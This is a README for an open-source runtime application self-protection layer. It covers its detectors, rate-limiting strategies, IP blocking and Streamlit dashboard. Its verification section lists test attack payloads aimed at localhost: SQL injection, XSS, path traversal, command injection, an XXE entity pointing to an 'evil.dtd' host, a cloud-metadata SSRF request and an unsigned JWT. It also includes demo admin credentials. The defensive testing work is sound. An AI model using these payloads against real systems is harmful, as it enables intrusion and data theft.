# RASP - Runtime Application Self-Protection System

A self-contained Runtime Application Self-Protection (RASP) layer built with **FastAPI**, **Redis**, **SQLite**, and **Streamlit**. It inspects every API request in real time without depending on an external firewall or WAF, combines baseline profiling and drift detection with static/behavioral attack detectors and automatic IP blocking, supports interchangeable rate-limiting strategies, and provides a live Streamlit dashboard for monitoring threats and blocked requests.

---

## Key Features

- **Real-Time Request Interception (`rasp/interceptor.py`)**
  - FastAPI/Starlette middleware (`RASPMiddleware`) that inspects path, query parameters, headers, and body on every incoming API request (excluding `/health`).
  - No external WAF or reverse-proxy dependency required.

- **Baseline Profiling and Drift Detection (`rasp/baseline_profiler.py`, `rasp/drift_analyzer.py`)**
  - Learns normal request body-size distributions per endpoint and HTTP method in Redis (sliding window of up to 1,000 samples).
  - Computes an adaptive P95-based threshold after 50 samples and flags anomalous drift scores (`LOW` < 15, `MEDIUM` 15-29, `HIGH` >= 30).

- **Static and Behavioral Attack Detection (`rasp/feature_extractor.py`, `rasp/classifier.py`, `rasp/behavioral_detector.py`)**
  - **SQL Injection** (including SQLMap-like multi-pattern sequences)
  - **Cross-Site Scripting (XSS)**
  - **Command Injection** (inspected across path, query, and body)
  - **Path Traversal** (`../`, `..\\`, `/etc/passwd`, `windows/system32`, etc.)
  - **XXE (XML External Entity)** (inspected across path, query, and body)
  - **SSRF (Server-Side Request Forgery)** (`127.0.0.1`, `localhost`, cloud metadata IPs)
  - **Parameter Spam** (excessive query parameters > 20)
  - **JWT / Auth Abuse** (empty Bearer token, malformed JWT, `alg: none`, missing signature, invalid header/payload, expired `exp`)
  - **Behavioral and Tool-Aware Detection** (SQLMap, Nikto, Nmap, Burp, OWASP ZAP, Acunetix, Metasploit, Arjun, FFuf, DirBuster, Gobuster, WFuzz, Commix, XSStrike, brute force, fuzzing, vulnerability scanning, credential stuffing, and payload flooding)

- **Automatic IP Blocking (`rasp/mitigator.py`)**
  - Automatically blocks offending IPs in Redis for `RATE_LIMIT_BLOCK_DURATION` seconds (default: `300` s / 5 minutes) upon `HIGH` drift, `CRITICAL`/`HIGH` attack detection, or rate-limit violations (when `BLOCK_ON_RATE_LIMIT=true`).
  - Supports `SAFE_MODE=true` for detect-only / dry-run operation.

- **Interchangeable Rate-Limiting Strategies (`rasp/rate_limiter.py`, `rasp/tool_aware_rate_limiter.py`)**
  - Switch strategies via `RATE_LIMIT_STRATEGY` in `.env`:
    - `token_bucket` (default) - smooth burst handling with continuous refill
    - `sliding_window` - timestamp-accurate enforcement using Redis sorted sets
    - `fixed_window` - lightweight per-window counter
    - `adaptive` - dynamically halves limits during traffic spikes (3x EMA average)
  - Enforces stricter per-endpoint limits for sensitive routes than public APIs (`config/constants.py`):

    | Endpoint | Max Requests | Window |
    |----------|-------------|--------|
    | `/login` | 5 | 60 s |
    | `/api/auth` | 5 | 60 s |
    | `/upload` | 2 | 1 s |
    | `/export` | 1 | 10 s |
    | `/api/users` | 10 | 1 s |
    | Default | 10 | 1 s |

  - Tool-aware overrides tighten limits further (1-5 req/min) when attack tools, brute force, fuzzing, or scanning patterns are detected.

- **Live Streamlit Dashboard (`dashboard/`)**
  - Four interactive tabs inside the authenticated admin console (`dashboard/welcome.py`):
    1. **Overview** - Live metrics (Total Events, Blocked Requests, High Risk, Adapted, Unique IPs), Risk Level chart, Top Attack Types chart.
    2. **Detailed Events** - Filter by risk level, attack type, time range, or **Blocked Only**, with full request context, evidence, block reason, and baseline adaptation metrics.
    3. **Request Sectors** - Attack breakdown grouped by security sector (Database, Client-Side, File System, Network, System Command, XML, Auth/JWT Abuse, Fuzzing/Enumeration, DoS/Resource Abuse, Rate Limit / Block, Behavioral Anomaly).
    4. **SOC Analyst** - Triage queue for flagging/unflagging Medium/High risk incidents via persistent `is_flagged` state.
  - **Settings and Export** - Toggle `SAFE_MODE`, filter attack types, and export security logs (including `is_blocked` and `block_reason`) as **CSV** or **JSON**.

---

## System Flow

```mermaid
flowchart TD
    Client["Client HTTP Request"] --> Health{"Path is /health?"}
    Health -- "Yes" --> App["FastAPI Route Handler (200 OK)"]
    Health -- "No" --> Extract["Extract Features (URL-decoded path, query, headers, body)"]
    Extract --> Blocked{"IP Blocked in Redis?"}
    Blocked -- "Yes" --> LogBlock["Log Event (is_blocked = true)"]
    LogBlock --> Deny403["Return 403 Forbidden"]
    Blocked -- "No" --> Whitelist{"IP in WHITELIST_IPS?"}
    Whitelist -- "No" --> RateLimit["Tool-Aware + Interchangeable Rate Limiter (token_bucket / sliding_window / fixed_window / adaptive)"]
    RateLimit -- "Exceeded" --> LogRL["Log Violation & Event (is_blocked = true)"]
    LogRL --> BlockRL["Auto-Block IP in Redis"]
    BlockRL --> Deny429["Return 429 Too Many Requests"]
    Whitelist -- "Yes" --> Baseline["Baseline Profiler & Drift Analyzer (Redis P95)"]
    RateLimit -- "Allowed" --> Baseline
    Baseline --> Classify["Static & Behavioral Classifier (SQLi, XSS, CmdI, Traversal, XXE, SSRF, Param Spam, JWT, Tools)"]
    Classify --> Risk{"HIGH Drift or CRITICAL/HIGH Attack?"}
    Risk -- "Yes" --> LogAttack["Log Threat Event (is_blocked = true)"]
    LogAttack --> BlockIP["Auto-Block IP in Redis (TTL 300s)"]
    BlockIP --> DenyAttack["Return 403 Forbidden"]
    Risk -- "No" --> LogClean["Log Event (is_blocked = false)"]
    LogClean --> App

    subgraph Storage["Data & Audit Layer"]
        Redis[("Redis / FakeRedis")]
        SQLite[("SQLite (runtime_events)")]
        AuditLog["rate_limit_violations.log"]
    end

    Baseline -.-> Redis
    RateLimit -.-> Redis
    BlockIP -.-> Redis
    LogBlock --> SQLite
    LogRL --> SQLite
    LogRL --> AuditLog
    LogAttack --> SQLite
    LogClean --> SQLite

    SQLite --> Dashboard["Streamlit Dashboard (Overview, Detailed Events, Sectors, SOC Analyst, Export)"]
```

---

## Quick Start

### Prerequisites
- Python 3.8+
- Redis (optional - automatically falls back to `fakeredis` if Redis is unavailable)

### Installation and Run
```bash
git clone https://github.com/BharathKumar19406/RASP.git
cd RASP

pip install -r requirements.txt

cp .env.example .env
# Windows PowerShell: Copy-Item .env.example .env

python run.py
```

### Services
- **Protected API**: `http://localhost:8000`
- **Health Check**: `http://localhost:8000/health`
- **Streamlit Dashboard**: `http://localhost:8501`
  - Default demo credentials (`utils/auth.py`): `admin@rasp.local` / `secure123`

To run the dashboard separately:
```bash
streamlit run dashboard/welcome.py --server.port=8501
```

---

## Configuration (`.env`)

| Variable | Default | Description |
|----------|---------|-------------|
| `DB_URL` | `sqlite:///./rasp.db` | SQLAlchemy database URL for event storage |
| `REDIS_URL` | `redis://localhost:6379` | Redis connection URL (falls back to `fakeredis`) |
| `LOG_SECRET_KEY` | `change-me-in-production` | Application log secret key |
| `SAFE_MODE` | `false` | When `true`, logs detections without blocking IPs |
| `RATE_LIMITING_ENABLED` | `true` | Enable/disable rate limiting middleware |
| `RATE_LIMIT_STRATEGY` | `token_bucket` | `token_bucket`, `sliding_window`, `fixed_window`, or `adaptive` |
| `RATE_LIMIT_DEFAULT_REQUESTS` | `10` | Fallback max requests per window for unlisted routes |
| `RATE_LIMIT_WINDOW_SECONDS` | `1` | Fallback window size (seconds) for unlisted routes |
| `BLOCK_ON_RATE_LIMIT` | `true` | Automatically block IPs that exceed rate limits |
| `RATE_LIMIT_BLOCK_DURATION` | `300` | IP block TTL in seconds |
| `TRACK_RATE_LIMIT_VIOLATIONS` | `true` | Write rate-limit violations to `rate_limit_violations.log` |

> **Note on `WHITELIST_IPS`**: By default, `127.0.0.1` and `::1` are whitelisted in `config/constants.py` so localhost bypasses rate limiting. Remove them from `WHITELIST_IPS` (or test from a non-loopback client) when testing rate limits locally.

---

## Quick Verification

```bash
curl http://localhost:8000/health

curl "http://localhost:8000/api/users?id=1%20UNION%20SELECT%201,2"

curl "http://localhost:8000/api/search?q=<script>alert(1)</script>"

curl "http://localhost:8000/files/../../etc/passwd"

curl -X POST http://localhost:8000/api/run -d "cmd=test; whoami"

curl -X POST http://localhost:8000/api/xml \
  -H "Content-Type: application/xml" \
  -d '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://example.com/evil.dtd">]>'

curl "http://localhost:8000/api/fetch?url=http://169.254.169.254/latest/meta-data/"

curl -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9." \
  http://localhost:8000/api/profile
```

---

## Project Files

| Path | Responsibility |
|------|----------------|
| `run.py` | Launches FastAPI API and Streamlit dashboard together |
| `requirements.txt` | Python dependencies |
| `.env.example` | Example environment configuration |
| `app/main.py` | FastAPI app, `/health`, event flagging endpoint, catch-all route |
| `config/constants.py` | Risk thresholds, endpoint rate limits, whitelist, security headers |
| `config/settings.py` | Environment variable loader |
| `config/thresholds.yaml` | Drift threshold configuration |
| `rasp/interceptor.py` | `RASPMiddleware` (blocks, rate limits, analysis, logging) |
| `rasp/feature_extractor.py` | Request feature and JWT/auth abuse extraction |
| `rasp/baseline_profiler.py` | Per-endpoint P95 baseline profiling |
| `rasp/drift_analyzer.py` | Behavioral drift scoring |
| `rasp/classifier.py` | Static and behavioral attack classification |
| `rasp/behavioral_detector.py` | Tool signatures, SQLMap, brute force, fuzzing, scanner detection |
| `rasp/rate_limiter.py` | Token bucket, sliding window, fixed window, adaptive strategies |
| `rasp/tool_aware_rate_limiter.py` | Strict tool/pattern-specific limit overrides |
| `rasp/mitigator.py` | Redis-backed IP blocking with `SAFE_MODE` support |
| `monitoring/logger.py` | SQLite event logger and rate-limit violation audit logger |
| `storage/db.py` | SQLAlchemy engine, session, and safe schema migration |
| `storage/models.py` | `RuntimeEvent` ORM model (`is_flagged`, `is_blocked`, `block_reason`) |
| `storage/redis_client.py` | Redis client with `fakeredis` fallback |
| `storage/redis_cache.py` | JSON helpers for Redis |
| `utils/auth.py` | Streamlit dashboard authentication |
| `utils/crypto.py` | SHA-256 hashing helpers |
| `utils/redis_keys.py` | Centralized Redis key builder |
| `dashboard/welcome.py` | Authenticated Streamlit entry point |
| `dashboard/config_pane.py` | Main navigation (Dashboard, Settings, Export Logs) |
| `dashboard/dashboard.py` | Live Overview, Detailed Events, Sectors, SOC Analyst tabs |
| `dashboard/settings.py` | `SAFE_MODE` toggle and attack type filter |
| `dashboard/export_logs.py` | CSV/JSON security log exporter |
